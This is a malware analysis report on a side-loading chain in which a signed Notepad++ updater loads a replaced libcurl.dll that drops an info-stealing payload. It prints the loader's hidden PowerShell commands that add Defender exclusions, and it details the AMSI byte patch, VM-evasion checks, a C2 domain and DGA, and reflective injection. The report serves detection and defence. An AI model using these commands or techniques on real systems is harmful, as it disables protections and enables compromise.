---
title: "PWS:Win64/Unknown!exe"
description: A 690,688-byte PE32+ x64 executable without .NET metadata, header timestamp 2026-11-29 07:44:22 UTC (a field that can be altered), with a version resource that presents it as the Microsoft Windows component svchost.exe (FileVersion 5.2.14952.897). It is the executable stage produced by the loader analysed with it; the evidence does not relate it to a known family.
authors: [Y2GX64]
category: Malware Analysis
date: 2026-12-09
---

## Summary

The sample is the final executable stage of a DLL side-loading chain. The chain begins with a signed Notepad++ WinGup setup program, `Setup.exe` (FileVersion 5.31), and a replaced `libcurl.dll` placed beside it. The setup program statically imports four `curl_easy_*` functions from `libcurl.dll`; when the first of those functions is called, the replaced DLL starts a loader thread, decrypts its own `odcfpvac` section, disables Defender path scanning, rebuilds a 690,688-byte payload and launches it from `%TEMP%` under a random eight-character name.

**The signed updater itself is not modified; the first `curl_easy_*` call into the replaced `libcurl.dll` is what starts the loader, and the loader produces the 690,688-byte payload whose SHA-256 matches the file observed running in both sandbox runs.** The payload applies process-level anti-analysis checks, patches `amsi.dll!AmsiOpenSession`, and contains code for scheduled-task persistence, a WebSocket check-in, an HTTP task download, registry chunk staging and reflective injection into a suspended `cmd.exe`. None of the persistence, check-in, download or injection stages produced matching runtime evidence: the two runs show the Defender exclusions, the dropped payloads and the payload process, but no domain resolution, no connection to the C2 ports and no scheduled task.

| | |
|---|---|
| Sample | `Setup.exe` (signed WinGup), `libcurl.dll` (replaced), `zVA8hU59.exe` (payload) |
| SHA-256 | `eaac64c113ebaba1fae924ad1b6239a44c8806bf2b85d8dc11a27ad65a981cc1` (Setup.exe); `19723e9fd096998b1b99dde7e69033c12c83f4cf9ca47568e8b790b0d0026a1d` (libcurl.dll); `96e95d05c43b5ea43414deec8ab83d7d78931caadaeb647b462f05bd5398df49` (payload) |
| Detection-style name | `PWS:Win64/Unknown!exe`, converted from the case label `PWSWin32Unknown!exe`; not checked against a Microsoft detection, and the label says Win32 while the payload is PE32+ x64 |
| Header timestamp | 2026-11-29 07:44:22 UTC (payload; the field can be altered) |
| Environment | Windows 10 2004 (run 1) and Windows 11 LTSC 2024 (run 2), sandbox, 2026-11-29 14:29 |
| Evidence | Three binaries with hashes; two sandbox runs; regshot registry diff; two Regshot hive snapshots; main capture `gtavi.pcapng` plus two triage captures; sandbox triage output |

A standalone execution-chain report accompanies this post.

## Concepts used in this sample

- **DLL side-loading.** A legitimate executable is started from a directory that also contains a malicious DLL with the name the executable imports. The loader resolves the import from the local directory before the system copy, so attacker code runs inside the signed process.
- **Section de-interleave packing.** The loader's `odcfpvac` section is rearranged: runs of two bytes are kept and the next `0x9A` bytes are skipped, until the whole section is rewritten in place. The result is executable code rather than data.
- **AMSI.** The Antimalware Scan Interface is the Windows interface that script hosts call before executing content. Patching `AmsiOpenSession` so it returns success causes later scans to be skipped.
- **Reflective injection.** A PE image is mapped into another process by the injector itself, with relocations and imports resolved in memory, instead of calling `LoadLibrary` in the target.
- **WebSocket upgrade.** An HTTP `GET` with `Upgrade: websocket` and a `Sec-WebSocket-Key` header switches the connection to framed messages. The sample sends a binary frame carrying a check-in string.
- **Domain generation algorithm (DGA).** A fixed procedure produces a list of candidate host names. Here six positions each choose one of two labels, giving 64 names under one suffix.

## High-level overview

<figure class="art-fig">
  <div class="fig-head">
    <div class="fig-title">Execution chain at a glance</div>
    <div class="fig-sub">Solid outlines were observed in both sandbox runs; dashed outlines are present in the code but not observed at runtime.</div>
  </div>
  <div class="fig-draw">
    <svg viewBox="0 0 980 250" role="img" aria-labelledby="fig1-title fig1-desc" xmlns="http://www.w3.org/2000/svg">
      <title id="fig1-title">Execution chain overview</title>
      <desc id="fig1-desc">Six stages: signed setup with sideloaded libcurl, loader decrypts and drops payload, payload startup and AMSI patch, self-copy and scheduled tasks, domain generation and WebSocket check-in, tasking and reflective injection. The last three stages are dashed because they were not observed at runtime.</desc>
      <defs>
        <marker id="arrow" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse">
          <path d="M0,0 L10,5 L0,10 z" fill="#4b5563"/>
        </marker>
      </defs>
      <g font-family="IBM Plex Sans, sans-serif" font-size="13" fill="#111827">
        <rect x="10" y="70" width="140" height="86" rx="8" fill="#f8fafc" stroke="#334155" stroke-width="1.5"/>
        <text x="80" y="96" text-anchor="middle" font-weight="600">1. Delivery</text>
        <text x="80" y="116" text-anchor="middle" font-size="11">signed Setup.exe</text>
        <text x="80" y="133" text-anchor="middle" font-size="11">+ replaced libcurl.dll</text>

        <rect x="175" y="70" width="140" height="86" rx="8" fill="#f8fafc" stroke="#334155" stroke-width="1.5"/>
        <text x="245" y="96" text-anchor="middle" font-weight="600">2. Loader</text>
        <text x="245" y="116" text-anchor="middle" font-size="11">odcfpvac decrypt</text>
        <text x="245" y="133" text-anchor="middle" font-size="11">payload to %TEMP%</text>

        <rect x="340" y="70" width="140" height="86" rx="8" fill="#f8fafc" stroke="#334155" stroke-width="1.5"/>
        <text x="410" y="96" text-anchor="middle" font-weight="600">3. Startup</text>
        <text x="410" y="116" text-anchor="middle" font-size="11">anti-analysis, mutex</text>
        <text x="410" y="133" text-anchor="middle" font-size="11">AMSI patch</text>

        <rect x="505" y="70" width="140" height="86" rx="8" fill="#fdfaf3" stroke="#b45309" stroke-width="1.5" stroke-dasharray="6 4"/>
        <text x="575" y="96" text-anchor="middle" font-weight="600">4. Persistence</text>
        <text x="575" y="116" text-anchor="middle" font-size="11">self-copy to ProgramData</text>
        <text x="575" y="133" text-anchor="middle" font-size="11">4 scheduled tasks</text>

        <rect x="670" y="70" width="140" height="86" rx="8" fill="#f3faf8" stroke="#0f766e" stroke-width="1.5" stroke-dasharray="6 4"/>
        <text x="740" y="96" text-anchor="middle" font-weight="600">5. Check-in</text>
        <text x="740" y="116" text-anchor="middle" font-size="11">64 .duckdns.org names</text>
        <text x="740" y="133" text-anchor="middle" font-size="11">WebSocket binary frame</text>

        <rect x="835" y="70" width="135" height="86" rx="8" fill="#fdf3f3" stroke="#b91c1c" stroke-width="1.5" stroke-dasharray="6 4"/>
        <text x="902" y="96" text-anchor="middle" font-weight="600">6. Tasking</text>
        <text x="902" y="116" text-anchor="middle" font-size="11">HTTP download</text>
        <text x="902" y="133" text-anchor="middle" font-size="11">reflective injection</text>

        <line x1="152" y1="113" x2="171" y2="113" stroke="#4b5563" stroke-width="1.5" marker-end="url(#arrow)"/>
        <line x1="317" y1="113" x2="336" y2="113" stroke="#4b5563" stroke-width="1.5" marker-end="url(#arrow)"/>
        <line x1="482" y1="113" x2="501" y2="113" stroke="#4b5563" stroke-width="1.5" stroke-dasharray="4 3" marker-end="url(#arrow)"/>
        <line x1="647" y1="113" x2="666" y2="113" stroke="#4b5563" stroke-width="1.5" stroke-dasharray="4 3" marker-end="url(#arrow)"/>
        <line x1="812" y1="113" x2="831" y2="113" stroke="#4b5563" stroke-width="1.5" stroke-dasharray="4 3" marker-end="url(#arrow)"/>

        <rect x="10" y="182" width="470" height="30" rx="6" fill="none" stroke="#334155" stroke-width="1"/>
        <text x="245" y="202" text-anchor="middle" font-size="11" fill="#334155">Observed in both runs: delivery, loader, payload startup, Defender exclusions, dropped payload process</text>
        <rect x="505" y="182" width="465" height="30" rx="6" fill="none" stroke="#6b7280" stroke-width="1" stroke-dasharray="5 4"/>
        <text x="737" y="202" text-anchor="middle" font-size="11" fill="#4b5563">Code only in these runs: self-copy, scheduled tasks, C2, task download, injection</text>
      </g>
    </svg>
  </div>
  <figcaption class="fig-cap">The signed setup program and the replaced DLL are the delivery pair. All activity from stage 4 onward is present in the binaries but has no matching runtime record in the supplied captures.</figcaption>
</figure>

## Indicators of compromise

### Files

| Path | Status | Hash | Role |
|---|---|---|---|
| `C:\Users\Admin\Documents\GTAVI.Launcher.setup\GTAVI Launcher setup\libcurl.dll` | Dropped | `19723e9fd096998b1b99dde7e69033c12c83f4cf9ca47568e8b790b0d0026a1d` | Replacement DLL placed next to the updater; loaded by `Setup.exe` on its first `curl_easy_*` call. Extracted with the archive. |
| `C:\Users\Admin\AppData\Local\Temp\zVA8hU59.exe` | Dropped | `96e95d05c43b5ea43414deec8ab83d7d78931caadaeb647b462f05bd5398df49` | Payload written by the loader and executed, run 1. |
| `C:\Users\Admin\AppData\Local\Temp\1bO5V2I2.exe` | Dropped | `96e95d05c43b5ea43414deec8ab83d7d78931caadaeb647b462f05bd5398df49` | Same payload written under a different random name, run 2. |
| `C:\Users\Admin\Documents\GTAVI.Launcher.setup\GTAVI Launcher setup\Setup.exe` | Pre-existing | `eaac64c113ebaba1fae924ad1b6239a44c8806bf2b85d8dc11a27ad65a981cc1` | Legitimate signed Notepad++ WinGup updater (FileVersion 5.31) used as the side-loading host. |
| `C:\Users\Admin\AppData\Local\Temp\GTAVI.Launcher.setup.zip` | Pre-existing | `517c2c95f7dc0c8492d4e6d531b7d272674d0268910f8404adf181c4ae242d0e` | Delivery archive present before the run; opened by Explorer during the run. |
| `C:\Windows\System32\cmd.exe` | Pre-existing | n/a | Target of the reflective injection path in the payload code; not observed as an injection target in these runs. |

The payload also contains a code path that copies itself to `C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe`; that path was not observed in the two runs, and no hash is recorded for it. No exfiltration bundle was observed. The sandbox placed PowerShell start-up artefacts (`__PSScriptPolicyTest_*.ps1`, `__PSScriptPolicyTest_*.psm1`), CLR usage logs and PowerShell `StartupProfileData` files; these are host and runtime artefacts, not sample files, and are not listed.

### Registry

| Key | Value | Purpose |
|---|---|---|
| `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\ProgramData` | `0` | Defender path exclusion created by the loader's PowerShell command. |
| `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\ProgramData\Windows\Microsoft` | `0` | Defender path exclusion for the self-copy directory. |
| `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\ProgramData\Microsoft\Windows` | `0` | Defender path exclusion for the second ProgramData directory named in the command. |
| `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Users\W10ANA~1\AppData\Local\Temp` | `0` | Defender path exclusion for the `%TEMP%` drop directory (`$env:TEMP` resolved by PowerShell). |
| `HKCU\Software\WinRAR\Libs` | chunk values | Code-only staging area for downloaded file chunks; not present in the supplied registry diff. |

No autostart key was created. The four scheduled tasks are written through the Task Scheduler service, not through a Run key; the task names do not appear in the registry diff or the hive snapshots.

### Mutexes

Not recorded in the evidence used for this post; the sandbox does not report mutex creation. The payload code creates `Global\RuntimeBrokerAds` (decrypted from `0x1400A3E50`) and compares `GetLastError()` with `0xB7` (`ERROR_ALREADY_EXISTS`) for single-instance behaviour.

### Command lines

```text
C:\Windows\Explorer.exe /idlist,,C:\Users\Admin\AppData\Local\Temp\GTAVI.Launcher.setup.zip
C:\Windows\System32\rundll32.exe C:\Windows\System32\shell32.dll,SHCreateLocalServerRunDll {9aa46009-3ce0-458a-a354-715610a075e6} -Embedding
"C:\Users\Admin\Documents\GTAVI.Launcher.setup\GTAVI Launcher setup\Setup.exe"
powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData','C:\ProgramData\Windows\Microsoft','C:\ProgramData\Microsoft\Windows'"
powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath $env:TEMP"
cmd.exe /C gpupdate /force
"C:\Users\Admin\AppData\Local\Temp\zVA8hU59.exe"
"C:\Users\Admin\AppData\Local\Temp\1bO5V2I2.exe"
```

The Explorer and `rundll32` lines are Windows shell actions that occurred during the run, not commands issued by the sample. The three exclusion and `gpupdate` commands are emitted by the loader with `CREATE_NO_WINDOW` and match the strings decrypted from `libcurl.dll`. The two payload paths are the two random names produced by the loader in runs 1 and 2.

### Network

| Indicator | Role |
|---|---|
| `moooooooooooops.cv` | Code-only host used for the HTTP task/file download in the payload (`GET /task/%s HTTP/1.1`). Not resolved in any supplied capture. |
| `moooooooooooops.cv:408` | Code-only destination port for the HTTP download. |
| `<six labels>.duckdns.org` | Code-only DGA space: six positions each choose `lav` or `ini`, giving 64 candidate names under the decrypted suffix `.duckdns.org`. |
| TCP 406 and TCP 408 | Code-only C2 ports carried in the payload configuration. No packet with either port appears in the captures. |
| `Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==` | Code-only WebSocket upgrade value sent during check-in; a public example value, not a host indicator. |
| Windows Update, OCSP/CRL hosts, `login.live.com`, `oneocsp.microsoft.com`, `fd.api.iris.microsoft.com`, SSDP `239.255.255.250:1900` | Lab and operating-system traffic in the captures; not indicators. |

### Packet correlation

No frame in `output/gtavi.pcapng` (1,208 packets, 576.745 s) contains TCP or UDP port 406 or 408, a DNS query for a `.duckdns.org` name, or a connection to `moooooooooooops.cv`. The 65 HTTP requests in the capture are certificate revocation (OCSP/CRL) requests and SSDP discovery traffic. The two triage captures likewise contain only Windows Update, OCSP and Microsoft account traffic and no C2 port. There is therefore no frame-to-step mapping for the check-in, download or tasking stages.

### Cross-run consistency

Run 1 (Windows 10 2004) and run 2 (Windows 11 LTSC 2024) executed the same three commands, produced payloads with the same SHA-256 and used different random payload names (`zVA8hU59.exe` and `1bO5V2I2.exe`). The four Defender exclusions appeared in both.
The task names were absent from both registry snapshots, and neither capture contains C2 traffic. The Windows 11 run additionally produced a Task Scheduler COM tag and a `svchost.exe -k GPSvcGroup` command line; the registry diff and hive counts show no task creation, so the tag is treated as sandbox instrumentation. `SetWindowsHookEx` on `Setup.exe`, `SeDebugPrivilege` adjustment and `WriteProcessMemory` chains attributed to `Setup.exe` are discussed under the sandbox-tag review.

### Other indicators

Strings recovered from the payload (all decrypted statically):

- `checkserver;` — check-in message prefix.
- `moooooooooooops.cv`, `406`, `408` — C2 host and candidate ports.
- `.duckdns.org` — DGA suffix.
- `8063822655`, `1.0.0`, `ready;`, `;version;`, `ping`, `pong`, `getinfo`, `info;`, `task` — protocol constants and version strings.
- `C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe` — self-copy path.
- `Global\RuntimeBrokerAds` — mutex.
- `HKCU\Software\WinRAR\Libs` — chunk staging key.

The machine identifier sent with `checkserver;` is the volume serial number of `C:\`, rendered as eight characters from the alphabet `0-9A-P`, not the host name or a hardware hash.

## Execution flow

### 1. Delivery

`Setup.exe` is a legitimate Notepad++ WinGup updater: PE32+ x64, CompanyName `Don HO`, OriginalFilename `gup.exe`, FileVersion/ProductVersion `5.31`, with an Authenticode certificate whose leaf CN is `Notepad++` (issuer `DigiCert Trusted G4 Code Signing RSA4096 SHA384 2021 CA1`, validity 2022-05-13 to 2025-05-14). The adjacent `libcurl.dll` is not a curl build: it has no import directory, 54 curl export names, a forged 360-byte `WIN_CERTIFICATE` overlay at file offset `0xB64400`, a section named `odcfpvac`, and version values `Alpine Ski House` / `icohlp.dll`.

`Setup.exe` imports exactly four functions from `libcurl.dll`: `curl_easy_init`, `curl_easy_setopt`, `curl_easy_perform`, `curl_easy_cleanup`. The update configuration `gup.xml` specifies application Version `4.6`, `InfoUrl` `https://notepad-plus-plus.org/update/getDownloadUrl.php`, SoftwareName `Notepad++` and SilentMode `yes`. The updater's `WinMain` (`0x14000EFD0`) parses `gup.xml` and `gupOptions.xml`, checks for an update through `DownloadFileWithLibcurl` (`0x14000CE00`), and would normally download and install an update.

### 2. Loader execution

All four imported `curl_easy_*` exports route through `FUN_18000E960` (`ArmLoaderOnce`): it resolves its APIs, tests a one-time flag with `FUN_180011220(&DAT_180AD3094)`, calls `CreateThread(..., 0x4000000, FUN_18000F500, ...)` and waits indefinitely. The thread runs `LoaderMain` (`0x18000F500`):

1. `FUN_18000F540` finds the `odcfpvac` section (RVA `0xAD5000`, size `0x92400`), changes protection to `PAGE_READWRITE`, rewrites the whole section in place with a de-interleave that keeps two bytes and skips `0x9A`, then XORs every byte with the 16-byte key `ba1c5bdcd0ba8024bde574acc92dd612`, and restores `PAGE_EXECUTE_READ`.
2. `FUN_180010180` runs three hidden commands through `FUN_180010E70` (prefix `cmd.exe /C ` for the third, `CreateProcessA` with `CREATE_NO_WINDOW` `0x08000000`):

```text
powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData','C:\ProgramData\Windows\Microsoft','C:\ProgramData\Microsoft\Windows'"
powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath $env:TEMP"
cmd.exe /C gpupdate /force
```

3. `FUN_180010240` allocates `0xC0000` bytes, de-interleaves four segments and decrypts them with four different primitives, writing four chunks at offsets `0`, `0x2A230`, `0x544F2`, `0x7E789`.
4. `FUN_180010420` writes exactly `0xA8A00` bytes to a file opened with `CreateFileW(0x40000000)`.
5. `FUN_18000FB40` builds the file name: eight random characters from `0-9A-Za-z` plus `.exe`, under the path returned by `GetTempPathW`.
6. `FUN_180010990` launches the file with `ShellExecuteEx` (four attempts).
7. The parent thread returns to the updater, which continues normally.

The rebuilt payload hash equals `96e95d05c43b5ea43414deec8ab83d7d78931caadaeb647b462f05bd5398df49`, the hash observed for both dropped names.

### 3. Payload startup

The payload entry `entry` (`0x140087D70`) is a control-flow-flattened state machine. It calls `FUN_1400046D0` first. That routine sleeps 500 ms and then applies:

- a display-mode check through `EnumDisplaySettingsW` (exits when a returned value is below `0x32`);
- `GetModuleHandleA` checks for 21 VM driver names (`VBoxMouse.sys`, `VBoxGuest.sys`, `VBoxSF.sys`, `VBoxVideo.sys`, `vmmouse.sys`, `vmhgfs.sys`, `vmci.sys`, `vm3dmp.sys`, `vmxnet.sys`, `qemupci.sys`, `qemupciserial.sys`, `qemupcivideo.sys`, `prl_boot.sys`, `prl_fs.sys`, `prl_eth.sys`, `prl_usb_mouse.sys`, `prl_memdev.sys`, `xenvbd.sys`, `xenfilt.sys`, `xen.sys`, `vboxdrv.sys`);
- device-path checks for `\\.\HGFS`, `\\.\VBoxMiniRdrDN`, `\\.\prl_usb_mouse`;
- CPUID hypervisor-bit and vendor-string checks (`KVMKVMKVM`, `VMwareVMware`, `XenVMMXenVMM`, `VBoxVBoxVBox`, `prl hyperv`, plus family substrings);
- Direct3D 9 adapter enumeration and comparison against VM GPU names (`VMware SVGA II`, `VMware SVGA 3D`, `VirtualBox Graphics Adapter`, `VirtualBox WDDM`, `QXL`, `Virtio GPU`, `Hyper-V Video`, `Parallels Display Adapter`, `Citrix`, `anyrun GPU`, `Standard VGA Graphics Adapter`, `Microsoft Basic Render Driver`);
- a CPUID brand-string check that exits when the brand contains `Broadwell` or `G6900`.

The sandbox tag `Checks VirtualBox DLLs` with the value `\??\VBoxMiniRdrDN` corresponds to the device-path check. The entry then creates `Global\RuntimeBrokerAds`, decrypts 13 configuration strings through `FUN_140001000` into a TLS block, resolves `user32` APIs (`FUN_14001DCB0`), patches AMSI (`FUN_140051500`), and starts three threads: `FUN_1400048D0` (performance-counter timing check), `FUN_140010F30` (after `Sleep(2000)`, `NtQueryInformationProcess` class `0x1E`, `ProcessDebugObjectHandle`) and `FUN_140016230`. The last thread calls `FUN_140016020`, which re-applies the ProgramData Defender exclusions with `cmd.exe /C` and `CREATE_NO_WINDOW`, then waits.

The AMSI patch loads `amsi.dll`, resolves `AmsiOpenSession`, changes three bytes at the function to `48 31 C0` (`xor rax, rax`) with `VirtualProtect` and `WriteProcessMemory`, and restores protection. No script content was scanned after this point in the payload process.

The payload configuration table (ciphertext at the given addresses, plaintext after the character transform):

| Ciphertext | Plaintext |
|---|---|
| `0x1400A3064` | `C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe` |
| `0x1400A30CA` | `moooooooooooops.cv` |
| `0x1400A30F0` | `406` |
| `0x1400A30F4` | `408` |
| `0x1400A30F8` | `8063822655` |
| `0x1400A3103` | `1.0.0` |
| `0x1400A3109` | `ready;` |
| `0x1400A3110` | `;version;` |
| `0x1400A311A` | `ping` |
| `0x1400A311F` | `pong` |
| `0x1400A3124` | `getinfo` |
| `0x1400A312C` | `info;` |
| `0x1400A3132` | `task` |

### 4. Self-copy and persistence

`FUN_140099400` compares the running module path with `C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe` using `CompareStringOrdinal` (case-insensitive). If the paths differ it deletes an existing destination after setting it to `FILE_ATTRIBUTE_NORMAL`, creates the directory with `FUN_14009E0F0`, calls `CopyFileW(self, dest, TRUE)`, restores attributes and starts the copy with `CreateProcessW`, then calls `ExitProcess(0)`.

`FUN_140076110` registers four tasks through the Task Scheduler COM interface (`FUN_140064150` and `FUN_14006D0D0`):

| Task name | Task folder | Logon delay |
|---|---|---|
| `SvcRestartTaskWindowsLogins` | `\Microsoft\Windows\SoftwareProtectionPlatform` | 0 |
| `ProgramDataUpdate` | `\Microsoft\Windows\RegisterDeviceAccountChange` | 5 |
| `ScheduledDef` | `\Microsoft\Windows\EDP` | 15 |
| `MicrosoftUpdaterMachineCore` | `\Microsoft\Windows\Location` | 30 |

The action is the current module path. Neither stage was observed: the payload ran from `%TEMP%` in both runs, and the task names are absent from the registry diff and both hive snapshots. Network state: not established (no traffic involved).

### 5. Check-in

`FUN_140087A10` builds 64 candidate names by choosing `lav` or `ini` at six positions and appending the decrypted suffix `.duckdns.org`; `FUN_140087110` resolves candidates with `getaddrinfo`, connects on port `406` and sleeps 200 ms between attempts. On success, `FUN_140076480` performs `WSAStartup(0x202)`, connects, sends the upgrade request (`GET / HTTP/1.1`, `Host: <candidate>`, `Upgrade: websocket`, `Connection: Upgrade`, `Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==`, `Sec-WebSocket-Version: 13`), receives up to `0x3FF` bytes, then sends a masked binary frame (`0x82`) carrying `checkserver;` + the volume-serial identifier + `;` + a 16-character token. A reply is treated as successful when its payload is 8 bytes.

The identifier comes from `FUN_14009DCA0`: `GetVolumeInformationA` on `C:\`, volume serial rendered as eight characters from `0-9A-P` and written over the plaintext `$00000000`. Network state: not established; no candidate resolved and no port-406 flow exists in the captures.

### 6. Tasking, download and injection

`FUN_14001F3B0` parses `;`-delimited task messages. The first field is a five-byte command prefix; the next is the task type, compared against ten-byte and nine-byte keywords. For the ten-byte type (creation) the parser takes a task name via an eight-byte key, a chunk identifier via a five-byte key, a parameter via an eight-byte key and the command text via a six-byte key. `FUN_14001E990` reassembles the file from `HKCU\Software\WinRAR\Libs` chunks (maximum `0x300000` bytes), and `FUN_14001F170` starts a suspended `C:\Windows\System32\cmd.exe` with `CREATE_NO_WINDOW | CREATE_SUSPENDED` (`0x08000004`), resumes it, sleeps 500 ms and injects through `FUN_14001C350`.

The injector validates the PE (`FUN_14009DA40`), allocates with `NtAllocateVirtualMemory(MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)`, writes headers, sections and a parameter string, writes a 0x38-byte structure containing `LoadLibraryA`, `GetProcAddress`, `RtlAddFunctionTable`, the image base, the value 1 and the parameter pointer, copies 0x1000 bytes of `FUN_14001BEF0`, calls `NtCreateThreadEx(0x1FFFFF)`, waits and frees with `NtFreeVirtualMemory(MEM_RELEASE)`. The stub applies DIR64 relocations, resolves imports, calls TLS callbacks and the entry point, and stores the base at `param[4]`.

The HTTP download path (`FUN_14001CDE0`) requests `GET /task/%s HTTP/1.1` from `moooooooooooops.cv:408`, parses `Content-Length`, caps the body at `0x300000` bytes and stores `0x32000`-byte chunks under `HKCU\Software\WinRAR\Libs`. The termination type (nine bytes) resolves a process by name and calls `TerminateProcess(handle, 1)` with `PROCESS_TERMINATE|SYNCHRONIZE`.

Network state: not established. No HTTP request to the host, no DNS query and no injection target appear in the captures; there is also no registry `WinRAR\Libs` key in the diff.

### Sandbox tags and heuristics reviewed

- `DLL Hijacking`: correct description of the delivery mechanism; attributed to `Setup.exe` loading the adjacent `libcurl.dll`.
- `Unsigned PE`: applies to the replaced `libcurl.dll` and the payload. `Setup.exe` itself carries a Notepad++ certificate; the certificate parses, but its signature was not cryptographically verified in this analysis.
- `Executes dropped EXE`: matches the loader's launch of the rebuilt payload from `%TEMP%`.
- `Checks VirtualBox DLLs` with `\??\VBoxMiniRdrDN`: matches the anti-VM device-path check in `FUN_140001EE0`; the tag value is the path, not a loaded module.
- PowerShell tags (4): the two exclusion commands are emitted by the loader, not by the payload process; the other PowerShell activity is sandbox instrumentation and start-up policy testing.
- `EnumeratesProcesses`: consistent with `FUN_14001CC50` resolving a process by name in the termination path, and with sandbox instrumentation.
- `AdjustPrivilegeToken SeDebugPrivilege` (and additional token privileges in the Windows 11 run): no `AdjustTokenPrivileges` call exists in the recovered payload call graph; the tag is attributed to sandbox instrumentation or to a stage not present in this image, and the mechanism is not established.
- `SetWindowsHookEx` on `Setup.exe`: no `SetWindowsHookEx` import or call exists in `Setup.exe` or in the recovered `libcurl.dll` code; treated as a sandbox instrumentation artefact.
- `WriteProcessMemory` chains from `Setup.exe` to PowerShell, `cmd.exe`, `gpupdate` and the payload: `Setup.exe` imports no `WriteProcessMemory`; the payload does, in its own process for the AMSI patch and through `NtWriteVirtualMemory` for injection. The cross-process attribution is recorded as a sandbox instrumentation artefact; the exact mechanism is not established.
- Task Scheduler COM (Windows 11 run only): the persistence code exists in the payload, but no task name from the code appears in the registry diff or the hive snapshots; no task creation is established.

## Reverse engineering notes

### Setup.exe (signed delivery stage)

804,688 bytes, PE32+ GUI x64, image base `0x140000000`, entry `0x14003FD40`, linker 14.40, timestamp 2024-10-25 01:21:22 UTC, certificate table RVA `0xC1E00` size 10,576 bytes. Imports: `libcurl.dll` (4), `COMCTL32` (1), `SHLWAPI` (6), `KERNEL32` (117), `USER32` (21), `GDI32` (1), `SHELL32` (3). No TLS callbacks.

| Address | Ghidra name | Assigned name | Callers | Callees / actions |
|---|---|---|---|---|
| `0x14000EFD0` | `FUN_14000efd0` | `WinMain` | CRT | Parses `-options`, `-verbose`, `--help`, `-clean`, `-unzipTo`, `-v`, `-p`; loads `nativeLang.xml`, `gup.xml`, `gupOptions.xml`; update check; download; unzip; close Notepad++ by class name; `ShellExecute` install |
| `0x140016EC0` | `FUN_140016ec0` | `ParseGupXml` | WinMain | Reads `GUPInput`, `Version`, `Param`, `InfoUrl`, `ClassName2Close`, `MessageBoxTitle`, `SilentMode`, `SoftwareName`, `SoftwareIcon`; validates yes/no; requires `InfoUrl` |
| `0x140018960` | `FUN_140018960` | `ParseGupOptionsXml` | WinMain | Reads option overrides (not used by the observed flow) |
| `0x14000E3C0` | `FUN_14000e3c0` | `ResolveDownloadDirectory` | WinMain | Checks `%TMP%`, `%TEMP%`, `%APPDATA%\Notepad++` |
| `0x14000E8D0` | `FUN_14000e8d0` | `NormalizeVersionString` | WinMain | Appends `.0.0.0` to short version strings |
| `0x14000CE00` | `FUN_14000ce00` | `DownloadFileWithLibcurl` | WinMain | `curl_easy_init`; setopt `0x2712` URL, `0x34=1`, `0x4E2B` callback `FUN_14000BDA0`, `0x2711` FILE*, `0x2B=0`, `0x4E58` callback `FUN_14000BDE0`, `0x2749` UA, `0x2722` referer, `0x271A` range, `0x2714` postfields, `0x3B` size, `0x6F=0xFFFFFFEF`, `0xD8=3`; `curl_easy_perform`; `curl_easy_cleanup`; hash-error string `Plugin package hash mismatched` |
| `0x14000BDA0` | `FUN_14000bda0` | write callback | curl | Writes received bytes to the output file |
| `0x14000BDE0` | `FUN_14000bde0` | progress callback | curl | Progress/abort handling |

The certificate parses to CN=`Notepad++`; the signature was not cryptographically verified (no verification tool was used). `gup.xml` Version `4.6` is the application version, not the updater version; the file's own version resource is 5.31.

### libcurl.dll (loader stage)

11,945,320 bytes, PE32+ DLL x64, image base `0x180000000`, entry `0xF4C0`, timestamp 2026-11-29 07:44:36 UTC, linker 8.0. No import directory. Sections: `.text` `0x1000/0x111A1`, `.rdata` `0x13000/0xABFC34`, `.data` `0xAD3000`, `.pdata` `0xAD4000`, `odcfpvac` `0xAD5000/0x92400`, `.rsrc` `0xB68000`. Overlay `WIN_CERTIFICATE` at `0xB64400`, length 360, blob `74ee99d5d761e641...`, not valid PKCS#7 (`header too long` from OpenSSL). Version values: `Alpine Ski House`, `Workspace helper binary`, `2.7.18148.822`, `icohlp`, `icohlp.dll`, `Power Policy Client`.

| Address | Ghidra name | Assigned name | Callers | Callees / actions |
|---|---|---|---|---|
| `0x18000F4C0` | `FUN_18000f4c0` | `DllMain` | loader | On `DLL_PROCESS_ATTACH` stores the base and calls `FUN_180011250` |
| `0x18000E960` | `FUN_18000e960` | `ArmLoaderOnce` | all four curl export stubs | Resolves APIs; one-time flag via `FUN_180011220(&DAT_180AD3094)`; `CreateThread(0, 0x4000000, FUN_18000F500, 0, 0, 0)`; `WaitForSingleObject(INFINITE)`; closes handles |
| `0x18000F500` | `FUN_18000f500` | `LoaderMain` | worker thread | `FUN_18000F540`; zero global; junk arithmetic `FUN_18000E790`; `FUN_18000F850` |
| `0x18000F540` | `FUN_18000f540` | `DecodeOdcfpvacSection` | LoaderMain | Finds `odcfpvac`; `VirtualProtect(0x4)`; whole-section de-interleave keep 2 / skip `0x9A`; XOR with 16-byte key `ba1c5bdcd0ba8024bde574acc92dd612`; `VirtualProtect(0x20)` |
| `0x180010180` | `FUN_180010180` | `RunPreparationCommands` | `FUN_18000F850` | Calls `FUN_180010E70(0x249D0, 200, 20000, 0)`, `(0x24AA0, 0x7B, 20000, 0)`, `(0x24B20, 0x10, 30000, 1)` |
| `0x180010E70` | `FUN_180010e70` | `ExecuteHiddenCommand` | preparation | Prefix `cmd.exe /C ` for the length-0x10 entry; XOR decrypt with key `cd44e05b4a1f108150dca9ceb34b00f2`; `CreateProcessA(..., CREATE_NO_WINDOW 0x08000000, ...)`; wait; zero buffers |
